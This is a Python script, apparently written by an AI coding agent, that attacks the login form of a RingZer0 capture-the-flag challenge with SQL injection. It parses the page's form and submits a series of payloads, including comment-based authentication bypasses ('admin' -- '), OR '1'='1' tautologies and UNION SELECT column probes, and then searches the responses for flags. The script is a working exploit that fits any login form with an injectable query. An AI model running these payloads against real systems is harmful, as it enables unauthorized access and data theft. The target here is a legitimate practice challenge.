#!/usr/bin/env python3
import html.parser
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10052/"


class FormParser(html.parser.HTMLParser):
    def __init__(self):
        super().__init__()
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self._current = {"attrs": attrs, "inputs": []}
            self.forms.append(self._current)
        elif tag in {"input", "textarea", "select", "button"} and self._current is not None:
            self._current["inputs"].append((tag, attrs))

    def handle_endtag(self, tag):
        if tag == "form":
            self._current = None


def fetch(url, data=None, method=None):
    headers = {"User-Agent": "codex-ringzer0-sqli-probe/1.0"}
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
    else:
        body = None
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    with urllib.request.urlopen(req, timeout=10) as resp:
        raw = resp.read()
        ctype = resp.headers.get("content-type", "")
        text = raw.decode("utf-8", "replace")
        return resp.status, resp.geturl(), ctype, text


def visible_text(html):
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", text).strip()


def main():
    status, url, ctype, html = fetch(BASE)
    print(f"GET {BASE} -> status={status} url={url} ctype={ctype} bytes={len(html)}")
    print("TITLE:", re.search(r"(?is)<title>(.*?)</title>", html).group(1).strip() if re.search(r"(?is)<title>(.*?)</title>", html) else "(none)")
    print("TEXT:", visible_text(html)[:1000])
    print("FLAG_LIKE:", re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+|FLAG\\{[^}]+\\}", html))

    parser = FormParser()
    parser.feed(html)
    print(f"FORMS: {len(parser.forms)}")
    for i, form in enumerate(parser.forms):
        print(f"FORM {i}: {form['attrs']}")
        for tag, attrs in form["inputs"]:
            print(f"  {tag}: {attrs}")

    if not parser.forms:
        return 0

    form = parser.forms[0]
    action = urllib.parse.urljoin(BASE, form["attrs"].get("action") or "")
    method = form["attrs"].get("method", "get").upper()
    names = [attrs.get("name") for _, attrs in form["inputs"] if attrs.get("name")]
    print("TARGET:", method, action, names)

    payloads = [
        ("baseline", {"username": "admin", "password": "admin"}),
        ("admin_comment_true", {"username": "admin' -- ", "password": "x"}),
        ("admin_comment_hash", {"username": "admin' #", "password": "x"}),
        ("or_true", {"username": "' OR '1'='1' -- ", "password": "x"}),
        ("or_false", {"username": "' OR '1'='2' -- ", "password": "x"}),
        ("union_nulls_1", {"username": "' UNION SELECT NULL -- ", "password": "x"}),
        ("union_nulls_2", {"username": "' UNION SELECT NULL,NULL -- ", "password": "x"}),
        ("union_flag_guess", {"username": "' UNION SELECT 1,flag FROM flag -- ", "password": "x"}),
    ]

    for label, data in payloads:
        submit = {}
        for name in names:
            lower = name.lower()
            if "user" in lower or "login" in lower or "name" in lower:
                submit[name] = data["username"]
            elif "pass" in lower:
                submit[name] = data["password"]
            else:
                submit[name] = data.get(name, "")
        try:
            if method == "GET":
                sep = "&" if urllib.parse.urlparse(action).query else "?"
                target = action + sep + urllib.parse.urlencode(submit)
                st, final, ct, out = fetch(target)
            else:
                st, final, ct, out = fetch(action, submit)
            text = visible_text(out)
            flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+|FLAG\\{[^}]+\\}", out)
            print(f"PROBE {label}: status={st} final={final} bytes={len(out)} flags={flags}")
            print("  TEXT:", text[:500])
        except Exception as exc:
            print(f"PROBE {label}: ERROR {exc}")


if __name__ == "__main__":
    sys.exit(main())
